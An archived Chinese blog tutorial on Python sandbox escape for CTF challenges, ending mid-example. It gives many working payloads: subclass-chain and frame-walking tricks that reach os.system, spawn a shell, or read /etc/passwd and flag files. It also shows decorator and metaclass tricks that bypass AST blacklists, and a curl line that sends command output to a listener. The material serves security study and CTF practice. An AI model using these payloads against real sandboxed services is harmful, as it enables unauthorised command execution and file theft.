---
title: 沙箱逃逸 | Blog of AyaN0
author: AyaN0
blog_name: Blog of AyaN0
blog_url: https://ayan0.top/
source_url: https://ayan0.top/blog/%E6%B2%99%E7%AE%B1%E9%80%83%E9%80%B8
published_at: '2025-05-05'
archived_at: '2026-12-29'
category: 06-cloud-container
tags: []
summary: 浅浅记一下无处不在的沙箱逃逸 这个东西还是要搭配例题的嗯嗯 misc手也能学会必须学会的小技巧 先介绍一些不太常规的再介绍常规的吧(密码的现在沙箱哪里还有常规的。。。) 先看一些进行信息收集的函数，信息收集完成后才好确定逃逸方向
license: 版权归原作者所有
content_hash: sha256:f4fd2f990bc2142966130d971e504ffa5c6ae3902474c190ffaabf6cf609b343
---

> **原文标题**：沙箱逃逸 | Blog of AyaN0
> **作者 / 博客**：AyaN0（[Blog of AyaN0](https://ayan0.top/)）
> **原文链接**：<https://ayan0.top/blog/%E6%B2%99%E7%AE%B1%E9%80%83%E9%80%B8>
> **发布日期**：2025-05-05 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

浅浅记一下无处不在的沙箱逃逸

这个东西还是要搭配例题的嗯嗯

# 沙箱逃逸从入门到放弃

## `Pyjail`

`misc`手也能学会~~必须学会~~的小技巧

先介绍一些不太常规的再介绍常规的吧(密码的现在沙箱哪里还有常规的。。。)

先看一些进行信息收集的函数，信息收集完成后才好确定逃逸方向

### 神必小帮手

#### dir()

```
dir()可以用于查看可用的内置函数
```

主要是用来找作为利用点的函数

#### `__dict__`

一键查属性

`m.x`等同于`m.__dict__[“x”]`,我们就可以用一些编码来绕过字符明文检`m.x`等同于`m.__dict__[“x”]`,我们就可以用一些编码来绕过字符明文检测

#### `getattr()`

看看你的属性呢，可以引入模块来执行命令，有种opcode的即视感(雾)

```
getattr(__import__('os'),"system")('whoami')
```

![image-20250703102411030](./images/01.webp)

#### `__getattribute__`

对象的内置方法，用于在访问对象的任意对象时自动调用

这是一个低级别的钩子，用于拦截属性访问，可以对其进行`重载`以`自定义属性访问行为`。

```
在调用时，一般都是__getattibute__先被调用，当抛出AttributeError 异常时，__getattr__ 才会被调用。
另外，所有的类都会有__getattribute__属性，而不一定有__getattr__属性
```

#### `__getitem__`

`__getitem__`方法适用于获取元素

当使用`obj[key]`这样的操作时，python就会自动调用它

这里的key可以是整数索引也可以是其他能当"标签"的键

而你可以用get方法来获得键的值

#### "破壁"函数

```
eval(input())
help()
breakpoint()
sh
```

### 妙手回春(self builtins)

有时沙箱中会用`exec`限制你的命名空间

因为`exec`的第二个参数是可以自定义的，通过修改，删除命名空间里的函数就达到了限制你操作的效果，例子来源于 iscc_2016_pycalc

```
def _hook_import_(name, *args, **kwargs):
    module_blacklist = ['os', 'sys', 'time', 'bdb', 'bsddb', 'cgi',
                        'CGIHTTPServer', 'cgitb', 'compileall', 'ctypes', 'dircache',
                        'doctest', 'dumbdbm', 'filecmp', 'fileinput', 'ftplib', 'gzip',
                        'getopt', 'getpass', 'gettext', 'httplib', 'importlib', 'imputil',
                        'linecache', 'macpath', 'mailbox', 'mailcap', 'mhlib', 'mimetools',
                        'mimetypes', 'modulefinder', 'multiprocessing', 'netrc', 'new',
                        'optparse', 'pdb', 'pipes', 'pkgutil', 'platform', 'popen2', 'poplib',
                        'posix', 'posixfile', 'profile', 'pstats', 'pty', 'py_compile',
                        'pyclbr', 'pydoc', 'rexec', 'runpy', 'shlex', 'shutil', 'SimpleHTTPServer',
                        'SimpleXMLRPCServer', 'site', 'smtpd', 'socket', 'SocketServer',
                        'subprocess', 'sysconfig', 'tabnanny', 'tarfile', 'telnetlib',
                        'tempfile', 'Tix', 'trace', 'turtle', 'urllib', 'urllib2',
                        'user', 'uu', 'webbrowser', 'whichdb', 'zipfile', 'zipimport']
    for forbid in module_blacklist:
        if name == forbid:        # don't let user import these modules
            raise RuntimeError('No you can\' import {0}!!!'.format(forbid))
    # normal modules can be imported
    return __import__(name, *args, **kwargs)

def sandbox_exec(command):      # sandbox user input
    result = 0
    __sandboxed_builtins__ = dict(__builtins__.__dict__)
    __sandboxed_builtins__['__import__'] = _hook_import_    # hook import
    del __sandboxed_builtins__['open']
    _global = {
        '__builtins__': __sandboxed_builtins__
    }

    ...
        exec command in _global     # do calculate in a sandboxed
    ...
```

1. 沙箱首先获取 `__builtins__`，然后依据现有的 `__builtins__` 来构建命名空间。
2. 修改 `__import__` 函数为自定义的`_hook_import_`
3. 删除 open 函数防止文件操作
4. exec 命令。

绕过方式：

由于 exec 运行在特定的命名空间里，可以通过获取其他命名空间里的 `__builtins__`（这个`__builtins__`保存的就是原始`__builtins__`的引用），比如 types 库，来执行任意命令：

```
__import__('types').__builtins__
__import__('string').__builtins__
```

### 继承链(no builtins)

什么?`builtins`被清光了?没事我有继承链

poc原理和SSTI相似，就是利用父类和子类之间的继承关系，不断访问内部属性来达到调用，实现文件读取或者RCE的效果

**前提是没有把attribute给你禁掉，禁掉之后这种方法就行不通了**

没禁掉的情况基本无敌吧大概

**RCE**

```
# os
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if x.__name__=="_wrap_close"][0]["system"]("ls")

# subprocess
[ x for x in ''.__class__.__base__.__subclasses__() if x.__name__ == 'Popen'][0]('ls')

# builtins
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if x.__name__=="_GeneratorContextManagerBase" and "os" in x.__init__.__globals__ ][0]["__builtins__"]

# help
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if x.__name__=="_GeneratorContextManagerBase" and "os" in x.__init__.__globals__ ][0]["__builtins__"]['help']

[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if x.__name__=="_wrap_close"][0]['__builtins__']

#sys
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "sys" in x.__init__.__globals__ ][0]["sys"].modules["os"].system("ls")

[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "'_sitebuiltins." in str(x) and not "_Helper" in str(x) ][0]["sys"].modules["os"].system("ls")

#commands (not very common)
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "commands" in x.__init__.__globals__ ][0]["commands"].getoutput("ls")

#pty (not very common)
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "pty" in x.__init__.__globals__ ][0]["pty"].spawn("ls")

#importlib
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "importlib" in x.__init__.__globals__ ][0]["importlib"].import_module("os").system("ls")
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "importlib" in x.__init__.__globals__ ][0]["importlib"].__import__("os").system("ls")

#imp
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "'imp." in str(x) ][0]["importlib"].import_module("os").system("ls")
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "'imp." in str(x) ][0]["importlib"].__import__("os").system("ls")

#pdb
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "pdb" in x.__init__.__globals__ ][0]["pdb"].os.system("ls")

# ctypes
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "builtins" in x.__init__.__globals__ ][0]["builtins"].__import__('ctypes').CDLL(None).system('ls /'.encode())

# multiprocessing
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "builtins" in x.__init__.__globals__ ][0]["builtins"].__import__('multiprocessing').Process(target=lambda: __import__('os').system('curl localhost:9999/?a=`whoami`')).start()
```

**File**

```
[ x for x in ''.__class__.__base__.__subclasses__() if x.__name__=="FileLoader" ][0].get_data(0,"/etc/passwd")
```

### 栈帧逃逸

先了解一些概念吧。

**栈帧**

**生成器**

生成器（Generator）是 Python 中一种特殊的迭代器，它可以通过简单的函数和表达式来创建。生成器的主要特点是能够逐个产生值，并且在每次生成值后保留当前的状态，以便下次调用时可以继续生成值。这使得生成器非常适合处理大型数据集或需要延迟计算的情况。

在 Python 中，生成器可以使用 yield 关键字来定义。yield 用于产生一个值，并在保留当前状态的同时暂停函数的执行。当下一次调用生成器时，函数会从上次暂停的位置继续执行，直到遇到下一个 yield 语句或者函数结束。

```python
def f():
    a=1
    while True:
        yield a
        a+=1
f=f()
print(next(f)) #1
print(next(f)) #2
print(next(f)) #3
next() 函数在Python中用于获取迭代器的下一个元素

#生成器表达式:
 gen_exp = (x * x for x in range(5))

 for num in gen_exp:
     print(num)
#类似于列表推导式，但使用小括号 () 而不是方括号 [] 来创建生成器表达式
```

**生成器属性**

`gi_code`: 生成器对应的code对象。
`gi_frame`: 生成器对应的frame（栈帧）对象。
`gi_running`: 生成器函数是否在执行。生成器函数在yield以后、执行yield的下一行代码前处于frozen状态，此时这个属性的值为0。
`gi_yieldfrom`：如果生成器正在从另一个生成器中 yield 值，则为该生成器对象的引用；否则为 None。
`gi_frame.f_locals`：一个字典，包含生成器当前帧的本地变量。

**着重介绍一下 gi_frame 属性**
`gi_frame` 是一个与生成器（generator）和协程（coroutine）相关的属性。它指向生成器或协程当前执行的帧对象（frame object），如果这个生成器或协程正在执行的话。帧对象表示代码执行的当前上下文，包含了局部变量、执行的字节码指令等信息。

下面是一个简单的示例，演示了如何使用生成器的 gi_frame 属性来获取生成器的当前帧信息:

```python
def my_generator():
    yield 1
    yield 2
    yield 3

gen = my_generator()

# 获取生成器的当前帧信息
frame = gen.gi_frame

# 输出生成器的当前帧信息
print("Local Variables:", frame.f_locals)
print("Global Variables:", frame.f_globals)
print("Code Object:", frame.f_code)
print("Instruction Pointer:", frame.f_lasti)
```

**栈帧(frame)**

在 Python 中，栈帧（stack frame），也称为帧（frame），是用于执行代码的数据结构。每当 Python 解释器执行一个函数或方法时，都会创建一个新的栈帧，用于存储该函数或方法的局部变量、参数、返回地址以及其他执行相关的信息。这些栈帧会按照调用顺序被组织成一个栈，称为调用栈。

栈帧包含了以下几个重要的属性：
`f_locals`: 一个字典，包含了函数或方法的局部变量。键是变量名，值是变量的值。
`f_globals`: 一个字典，包含了函数或方法所在模块的全局变量。键是全局变量名，值是变量的值。
`f_code`: 一个代码对象（code object），包含了函数或方法的字节码指令、常量、变量名等信息。
`f_lasti`: 整数，表示最后执行的字节码指令的索引。
`f_back`: 指向上一级调用栈帧的引用，用于构建调用栈

#### **生成器栈帧逃逸**

原理其实就是生成器的栈帧对象通过`f_back`不断返回前一帧从而去获取`globals`全局符号表

```python
s3cret="this is flag"
def f():
        yield g.gi_frame.f_back.f_back.f_back

g = f().gi_frame  #生成器
print("Local Variables:", g.f_globals)
```

在这里其实就可以看到成功逃出

![image-20250506102803052](./images/02.webp)

而查看locals时就会发现是空列表

![image-20250506102848722](./images/03.webp)

模拟一下沙箱的操作

```python
codes='''
def waff():
    def f():
        yield g.gi_frame.f_back

    g = f()  #生成器
    frame = next(g) #获取到生成器的栈帧对象
    b = frame.f_back.f_back.f_globals['s3cret'] #返回并获取前一级栈帧的globals
    return b
b=waff()
'''
locals={}
code = compile(codes, "test", "exec")
exec(code,locals)
print(locals["b"])
#使用next获取到的就是yield定义的值，这里获取到的就是g.gi_frame.f_back
#使用g.gi_frame.f_back的话，那么g = f()就必须为g，用的就是这个生成器对象的栈帧
#compile(codes, "test", "exec")就是设置了名称为test的python沙箱环境
```

运行得到 `this is flag` ,成功逃逸出沙箱获取到`s3cret`变量值

这里也可以使用`f_locals`去代替`f_globals`效果是相同的，但是要注意，`locals`返回的是局部符号表，它包含了在当前函数或方法内部定义的变量。这些局部变量只在当前函数或方法的执行过程中存在，并且只能在该函数或方法内部访问。当函数执行完毕后，这些局部变量就会被销毁。

怎么用呢，可以用来配合修改函数；也可以拿`_globals`反打rce

```
2024L3HCTF 打int函数返回值 参考链接:https://xz.aliyun.com/news/13075
```

#### **异常栈帧逃逸**

通过主动抛出异常+抓抛出错误的栈帧来逃逸沙箱

给一串简单的实例:

```python
try:
    1/0
except Exception as e:
    frame=e.__traceback__.tb_frame
    builtins=frame.f_globals['__builtins__']
    builtins.__import__('os').system('whoami')
```

![image-20250603194452776](./images/04.webp)

可以看到成功执行了。

#### 异步栈帧逃逸

```python
async def a():
    pass
a().cr_frame.f_globals
```

### 变量覆盖与函数篡改

优雅啊，很优雅啊。。

这里简单一些的就是给出blacklist但是是可控的，可以直接改变量然后直接执行命令就可以了

在 Python 中，sys 模块提供了许多与 Python 解释器和其环境交互的功能，包括对全局变量和函数的操作。在沙箱中获取 sys 模块就可以达到变量覆盖与函数擦篡改的目的.

sys.modules 存放了现有模块的引用, 通过访问 `sys.modules['__main__']` 就可以访问当当前模块定义的所有函数以及全局变量

```
>>> aaa = 'bbb'
>>> def my_input():
...     dict_global = dict()
...     while True:
...       try:
...           input_data = input("> ")
...       except EOFError:
...           print()
...           break
...       except KeyboardInterrupt:
...           print('bye~~')
...           continue
...       if input_data == '':
...           continue
...       try:
...           complie_code = compile(input_data, '<string>', 'single')
...       except SyntaxError as err:
...           print(err)
...           continue
...       try:
...           exec(complie_code, dict_global)
...       except Exception as err:
...           print(err)
...
>>> import sys
>>> sys.modules['__main__']
<module '__main__' (built-in)>
>>> dir(sys.modules['__main__'])
['__annotations__', '__builtins__', '__doc__', '__loader__', '__name__', '__package__', '__spec__', 'aaa', 'my_input', 'sys']
>>> sys.modules['__main__'].aaa
'bbb'
```

除了通过 sys 模块来获取当前模块的变量以及函数外,还可以通过 `__builtins__`篡改内置函数等,这只是一个思路.

总体来说,只要获取了某个函数或者变量就可以篡改, 难点就在于获取.

#### 利用 gc 获取已删除模块

这个思路来源于 [writeup by fab1ano – github](https://github.com/fab1ano/hxp-ctf-20/tree/master/audited)

这道题的目标是覆盖 `__main__` 中的 `__exit` 函数,但是题目将 `sys.modules['__main__']` 删除了,无法直接获取.

```
for module in set(sys.modules.keys()):
    if module in sys.modules:
        del sys.modules[module]
```

`gc` 是Python的内置模块，全名为”garbage collector”，中文译为”垃圾回收”。`gc` 模块主要的功能是提供一个接口供开发者直接与 Python 的垃圾回收机制进行交互。

Python 使用了引用计数作为其主要的内存管理机制，同时也引入了循环垃圾回收器来检测并收集循环引用的对象。`gc` 模块提供了一些函数，让你可以直接控制这个循环垃圾回收器。

下面是一些 `gc` 模块中的主要函数：

1. `gc.collect(generation=2)`：这个函数会立即触发一次垃圾回收。你可以通过 `generation` 参数指定要收集的代数。Python 的垃圾回收器是分代的，新创建的对象在第一代，经历过一次垃圾回收后仍然存活的对象会被移到下一代。
2. `gc.get_objects()`：这个函数会返回当前被管理的所有对象的列表。
3. `gc.get_referrers(*objs)`：这个函数会返回指向 `objs` 中任何一个对象的对象列表。

exp 如下

```
for obj in gc.get_objects():
    if '__name__' in dir(obj):
        if '__main__' in obj.__name__:
            print('Found module __main__')
            mod_main = obj
        if 'os' == obj.__name__:
            print('Found module os')
            mod_os = obj
mod_main.__exit = lambda x : print("[+] bypass")
```

在 3.11 版本和 python 3.8.10 版本中测试发现会触发 gc.get_objects hook 导致无法成功.

#### 利用 traceback 获取模块

这个思路来源于 [writeup by hstocks – github](https://github.com/hstocks/ctf_writeups/blob/master/2020/hxp/audited/README.md)

主动抛出异常, 并获取其后要执行的代码, 然后将`__exit` 进行替换, 思路也是十分巧妙.

```
try:
    raise Exception()
except Exception as e:
    _, _, tb = sys.exc_info()
    nxt_frame = tb.tb_frame

    # Walk up stack frames until we find one which
    # has a reference to the audit function
    while nxt_frame:
        if 'audit' in nxt_frame.f_globals:
            break
        nxt_frame = nxt_frame.f_back

    # Neuter the __exit function
    nxt_frame.f_globals['__exit'] = print

    # Now we're free to call whatever we want
    os.system('cat /flag*')
```

但是实际测试时使用 python 3.11 发现 `nxt_frame = tb.tb_frame` 会触发 `object.__getattr__` hook. 不同的版本中触发 hook 的地方会有差异,这个 payload 可能仅在 python 3.9 (题目版本)中适用

### 模块重载(原module被篡改)

为什么要**重载**呢？因为目标模块/方法在一开始就被**删除/覆盖**了，但是通过一些手段，就可以重新加载这些模块

```bash
>>> __builtins__.__dict__['eval']
<built-in function eval>
>>> del __builtins__.__dict__['eval']
>>> __builtins__.__dict__['eval']
Traceback (most recent call last):
  File "<stdin>", line 1, in <module>
KeyError: 'eval'
```

#### 函数行为重载

<https://docs.python.org/3/library/functions.html#exec>

神秘的重载机制

> If the *globals* dictionary does not contain a value for the key `__builtins__`, a reference to the dictionary of the built-in module [`builtins`](https://docs.python.org/3/library/builtins.html#module-builtins) is inserted under that key. Overriding `__builtins__` can be used to restrict or change the available names, but this is **not** a security mechanism: the executed code can still access all builtins.

所以当在受限的builtins时

可以直接`del __builtins__`让其重新加载`__builtins__`

从而直接逃逸到全局

#### reload 重新加载

reload函数在不同版本中的位置不同

```
Python 2.x
>>>reload(module)

Python 2.x-3.3
>>>import imp
>>>impo.reload(module)

Python 3.4-latest
>>>import importlib
>>>importlib.reload(module)
```

reload 函数可以重新加载模块，这样被删除的函数能被重新加载

```
>>> __builtins__.__dict__['eval']
<built-in function eval>
>>> del __builtins__.__dict__['eval']
>>> __builtins__.__dict__['eval']
Traceback (most recent call last):
  File "<stdin>", line 1, in <module>
KeyError: 'eval'
>>> reload(__builtins__)
<module '__builtin__' (built-in)>
>>> __builtins__.__dict__['eval']
<built-in function eval>
```

在 Python 3 中，reload() 函数被移动到 `importlib` 模块中，所以如果要使用 reload() 函数，需要先导入 `importlib` 模块。

貌似新版本的 python 即使运行了 `importlib.reload` 也无法恢复了。

```
>>> importlib.reload(__builtins__)
<module 'builtins' (built-in)>
>>> __builtins__.__dict__['eval']
Traceback (most recent call last):
  File "<stdin>", line 1, in <module>
KeyError: 'eval'
```

#### 恢复 `sys.modules`

一些过滤中可能将 `sys.modules['os']` 进行修改. 这个时候即使将 `os` 模块导入进来,也是无法使用的.

```
>>> sys.modules['os'] = 'not allowed'
>>> __import__('os').system('ls')
Traceback (most recent call last):
  File "<stdin>", line 1, in <module>
AttributeError: 'str' object has no attribute 'system'
```

由于很多别的命令执行库也使用到了 os,因此也会受到相应的影响,例如 subprocess

```
>>> __import__('subprocess').Popen('whoami', shell=True)
Traceback (most recent call last):
  File "<stdin>", line 1, in <module>
  File "/home/kali/.pyenv/versions/3.8.10/lib/python3.8/subprocess.py", line 688, in <module>
    class Popen(object):
  File "/home/kali/.pyenv/versions/3.8.10/lib/python3.8/subprocess.py", line 1708, in Popen
    def _handle_exitstatus(self, sts, _WIFSIGNALED=os.WIFSIGNALED,
AttributeError: 'str' object has no attribute 'WIFSIGNALED'
```

由于 import 导入模块时会检查 sys.modules 中是否已经有这个类，如果有则不加载,没有则加载.因此我们只需要将 os 模块删除,然后再次导入即可.

```
sys.modules['os'] = 'not allowed' # oj 为你加的

del sys.modules['os']
import os
os.system('ls')
```

#### globals()

有些时候沙箱会设置

```
def blacklist_fun_callback(*args):
    print("Player! It's already banned!")

vars = blacklist_fun_callback
attr = blacklist_fun_callback
dir = blacklist_fun_callback
getattr = blacklist_fun_callback
exec = blacklist_fun_callback
__import__ = blacklist_fun_callback
compile = blacklist_fun_callback
```

来覆盖内置函数，限制函数的使用。

但是`builtins`是一个不可变的模块对象，这样修改仅能够在当前的作用域中生效，而 globals() 中存放了 builtins 模块的索引，因此可以通过下面的方式获取到原始的方法。

```
 globals()["__builtins__"]['breakpoint']
```

但是题目如果使用了下面的方式来删除，那就没有办法了，即使 reload 重新导入 `builtins` 模块，较新版本的 python 中也无法恢复。

```
del globals()["__builtins__"].breakpoint
```

### AST

AST 沙箱会将用户的输入转化为操作码,此时字符串层面的变换基本上没用了,一般情况下考虑绕过 AST 黑名单. 例如下面的沙箱禁止了 `ast.Import|ast.ImportFrom|ast.Call` 这三类操作, 这样一来就无法导入模块和执行函数.

```
import ast
import sys
import os

def verify_secure(m):
  for x in ast.walk(m):
    match type(x):
      case (ast.Import|ast.ImportFrom|ast.Call):
        print(f"ERROR: Banned statement {x}")
        return False
  return True

abspath = os.path.abspath(__file__)
dname = os.path.dirname(abspath)
os.chdir(dname)

print("-- Please enter code (last line must contain only --END)")
source_code = ""
while True:
  line = sys.stdin.readline()
  if line.startswith("--END"):
    break
  source_code += line

tree = compile(source_code, "input.py", 'exec', flags=ast.PyCF_ONLY_AST)
if verify_secure(tree):  # Safe to execute!
  print("-- Executing safe code:")
  compiled = compile(source_code, "input.py", 'exec')
  exec(compiled)
```

下面的 without call 来源于 hacktricks

#### without call

如果基于 AST 的沙箱限制了执行函数,那么就需要找到一种不需要执行函数的方式执行系统命令.

##### **装饰器**

利用 payload 如下，乍一看可能有些迷惑，但该 payload 实际上等效于 exec(input(X))

```
@exec
@input
class X:
    pass
```

当我们输入上述的代码后, Python 会打开输入,此时我们再输入 payload 就可以成功执行命令.

```
>>> @exec
... @input
... class X:
...     pass
...
<class '__main__.X'>__import__("os").system("ls")
```

由于装饰器不会被解析为调用表达式或语句, 因此可以绕过黑名单, 最终传入的 payload 是由 input 接收的, 因此也不会被拦截.

其实这样的话,构造其实可以有很多,比如使用单层的装饰器，打开 help 函数.

```
@help
class X:
    pass
```

这样可以直接进入帮助文档:

```
Help on class X in module __main__:

class X(builtins.object)
 |  Data descriptors defined here:
 |
 |  __dict__
 |      dictionary for instance variables (if defined)
 |
 |  __weakref__
 |      list of weak references to the object (if defined)
(END)
```

再次输入 !sh 即可打开 /bin/sh

或是给装饰器加一些参数。

```
import os

def fake_wrapper(f):
  return '/bin/sh'

@getattr(os,"system")
@fake_wrapper
def something():
  pass
```

相当于：

```
getattr(os,"system")(fake_wrapper(something))
```

亦或者自定义一个装饰器：

```
import os

def fake_wrapper(f):
  return '/bin/sh'

@os.system
@fake_wrapper
def something():
  pass
```

相当于 `os.system(fake_wrapper(something))`，也就是 `os.system(‘/bin/sh’)`

##### **函数覆盖**

我们知道在 Python 中获取一个的属性例如 `obj[argument]` 实际上是调用的 `obj.__getitem__` 方法.因此只需要覆盖其 `__getitem__` 方法, 即可在使用 `obj[argument]` 执行代码:

```
>>> class A:
...     __getitem__ = exec
...
>>> A()['__import__("os").system("ls")']
```

但是这里调用了 A 的构造函数, 因此 AST 中还是会出现 `ast.Call`. 如何在不执行构造函数的情况下获取类实例呢?

**`metaclass` 利用**

Python 中提供了一种元类(`metaclass`)概念。元类是创建类的“类”。在 Python中，类本身也是对象，元类就是创建这些类（即类的对象）的类。

元类在 Python 中的作用主要是用来创建类。类是对象的模板，而元类则是类的模板。元类定义了类的行为和属性，就像类定义了对象的行为和属性一样。

下面是基于元类的 payload, 在不使用构造函数的情况下触发

```
class Metaclass(type):
    __getitem__ = exec

class Sub(metaclass=Metaclass):
    pass

Sub['import os; os.system("sh")']
```

除了 `__getitem__` 之外其他方法的利用方式如下:

```
__sub__ (k - 'import os; os.system("sh")')
__mul__ (k * 'import os; os.system("sh")')
__floordiv__ (k // 'import os; os.system("sh")')
__truediv__ (k / 'import os; os.system("sh")')
__mod__ (k % 'import os; os.system("sh")')
__pow__ (k**'import os; os.system("sh")')
__lt__ (k < 'import os; os.system("sh")')
__le__ (k <= 'import os; os.system("sh")')
__eq__ (k == 'import os; os.system("sh")')
__ne__ (k != 'import os; os.system("sh")')
__ge__ (k >= 'import os; os.system("sh")')
__gt__ (k > 'import os; os.system("sh")')
__iadd__ (k += 'import os; os.system("sh")')
__isub__ (k -= 'import os; os.system("sh")')
__imul__ (k *= 'import os; os.system("sh")')
__ifloordiv__ (k //= 'import os; os.system("sh")')
__idiv__ (k /= 'import os; os.system("sh")')
__itruediv__ (k /= 'import os; os.system("sh")') (Note that this only works when from __future__ import division is in effect.)
__imod__ (k %= 'import os; os.system("sh")')
__ipow__ (k **= 'import os; os.system("sh")')
__ilshift__ (k<<= 'import os; os.system("sh")')
__irshift__ (k >>= 'import os; os.system("sh")')
__iand__ (k = 'import os; os.system("sh")')
__ior__ (k |= 'import os; os.system("sh")')
__ixor__ (k ^= 'import os; os.system("sh")')
```

示例:

```
class Metaclass(type):
    __sub__ = exec

class Sub(metaclass=Metaclass):
    pass

Sub-'import os; os.system("sh")'
```

**exceptions 利用**

利用 exceptions 的目的也是为了绕过显示地实例化一个类, 如果一个类继承了 Exception 类, 那么就可以通过 raise 关键字来实例化. payload 如下:

```
class RCE(Exception):
    def __init__(self):
        self += 'import os; os.system("sh")'
    __iadd__ = exec

raise RCE
```

raise 会进入 RCE 的 `__init__`, 然后触发 `__iadd__` 也就是 exec.

当然, 触发异常不一定需要 raise, 主动地编写错误代码也可以触发,与是就有了如下的几种 payload.

```
class X:
    def __init__(self, a, b, c):
        self += "os.system('sh')"
    __iadd__ = exec
sys.excepthook = X
1/0
```

这个 payload 中直接将 sys.excepthook 进行覆盖,任何异常产生时都会触发.

```
class X():
  def __init__(self, a, b, c, d, e):
    self += "print(open('flag').read())"
  __iadd__ = eval
__builtins__.__import__ = X
{}[1337]
```

这个 payload 将 `__import__` 函数进行覆盖, 最后的 {}[1337] 在正常情况下会引发 KeyError 异常，因为 Python 在引发异常时会尝试导入某些模块（比如traceback 模块），导入时就会触发 `__import__`.

##### 通过 license 函数读取文件

```
__builtins__.__dict__["license"]._Printer__filenames=["/etc/passwd"]
a = __builtins__.help
a.__class__.__enter__ = __builtins__.__dict__["license"]
a.__class__.__exit__ = lambda self, *args: None
with (a as b):
    pass
```

上面的 payload 修改内建函数 license 的文件名列表为 /etc/passwd 当调用 `license()` 时会打印这个文件的内容.

```
>>> __builtins__.__dict__["license"]._Printer__filenames
['/usr/lib/python3.11/../LICENSE.txt', '/usr/lib/python3.11/../LICENSE', '/usr/lib/python3.11/LICENSE.txt', '/usr/lib/python3.11/LICENSE', './LICENSE.txt', './LICENSE']
```

payload 中将 help 类的 `__enter__` 方法覆盖为 `license` 方法, 而 with 语句在创建上下文时会调用 help 的`__enter__`, 从而执行 `license` 方法. 这里的 help 类只是一个载体, 替换为其他的支持上下文的类或者自定义一个类也是可以的. 例如:

```
class MyContext:
    pass

__builtins__.__dict__["license"]._Printer__filenames=["/etc/passwd"]
a = MyContext()
a.__class__.__enter__ = __builtins__.__dict__["license"]
a.__class__.__exit__ = lambda self, *args: None
with (a as b):
    pass
```

#### 打印 AST

```
import os
import ast

BAD_ATS = {
  ast.Attribute,
  ast.AST,
  ast.Subscript,
  ast.comprehension,
  ast.Delete,
  ast.Try,
  ast.For,
  ast.ExceptHandler,
  ast.With,
  ast.Import,
  ast.ImportFrom,
  ast.Assign,
  ast.AnnAssign,
  ast.Constant,
  ast.ClassDef,
  ast.AsyncFunctionDef,
}

a = '''
[
    system:=111,
    bash:=222
]
'''
print(ast.dump(ast.parse(a, mode='exec'), indent=4))

for x in ast.walk(compile(a, "<QWB7th>", "exec", flags=ast.PyCF_ONLY_AST)):
  if type(x) in BAD_ATS:
    print(type(x))
    exit()

print("[+] OK")
```

#### 绕过 ast.Attribute 获取属性

如何绕过 ast.Attribute？python 3.10 中引入了一个新的特性：match/case，类似其他语言中的 switch/case，但 match/case 更加强大，除了可以匹配数字字符串之外，还可以匹配字典、对象等。

最简单的示例，匹配字符串：

```
item = 2

match item:
    case 1:
        print("One")
    case 2:
        print("Two")

# Two
```

还可以匹配并自动赋值给局部变量，传入 (1,2) 时，会进入第二个分支，并对 x,y 赋值。

```
item = (1, 2)

match item:
    case (x, y, z):
        print(f"{x} {y} {z}")
    case (x, y):
        print(f"{x} {y}")
    case (x,):
        print(f"{x}")
```

对于基本类型的匹配比较好理解，下面是一个匹配类的示例：

```
class AClass:
    def __init__(self, value):
        self.thing = value

item = AClass(32)

match item:
    case AClass(thing=x):
        print(f"Got {x = }!")

# Got x = 32!
```

在这个示例中，重点关注`case AClass(thing=x)`，这里的含义并非是将 x 赋值给 thing，我们需要将其理解为一个表达式，表示匹配类型为 `AClass` 且存在 thing 属性的对象，并且 thing 属性值自动赋值给 x。

这样一来就可以在不适用 . 号的情况下获取到类的属性值。例如获取 `''.__class__`，可以编写如下的 match/case 语句：

```
match str():
    case str(__class__=x):
        print(x==''.__class__)

# True
```

可以看到 x 就是 `''.__class__`. 因为所有的类都输入 object 类，所以可以使用 object 来替代 str，这样就无需关注匹配到的到底是哪个类。

```
match str():
    case object(__class__=x):
        print(x==''.__class__)

# True
```

再测试一下该 payload 的 AST：

```
import os
import ast

a = '''
match str():
    case str(__class__=x):
        print(x)
'''
print(ast.dump(ast.parse(a, mode='exec'), indent=4))
```

AST 如下：

```
Module(
    body=[
        Match(
            subject=Call(
                func=Name(id='str', ctx=Load()),
                args=[],
                keywords=[]),
            cases=[
                match_case(
                    pattern=MatchClass(
                        cls=Name(id='str', ctx=Load()),
                        patterns=[],
                        kwd_attrs=[
                            '__class__'],
                        kwd_patterns=[
                            MatchAs(name='x')]),
                    body=[
                        Expr(
                            value=Call(
                                func=Name(id='print', ctx=Load()),
                                args=[
                                    Name(id='x', ctx=Load())],
                                keywords=[]))])])],
    type_ignores=[])
```

可以看到确实没有 Attribute，依据这个原理，就可以绕过 ast.Attribute

我们可以构造替代 `''.__class__.__base__.__subclasses__()`的 payload：

```
match str():
    case object(__class__=clazz):
        match clazz:
            case object(__base__=bass):
                match bass:
                    case object(__subclasses__=subclazz):
                        print(subclazz)
```

**那么机理是什么呢?**我们看看官方文档

![image-20250923192727274](./images/05.webp)

我们敏感的发现里面有一个类模式

```python
class Point:
    def __init__(self, x, y):
        self.x = x
        self.y = y

def where_is(point):
    match point:
        case Point(x=0, y=0):
            print("Origin")
        case Point(x=0, y=y):
            print(f"Y={y}")
        case Point(x=x, y=0):
            print(f"X={x}")
        case Point():
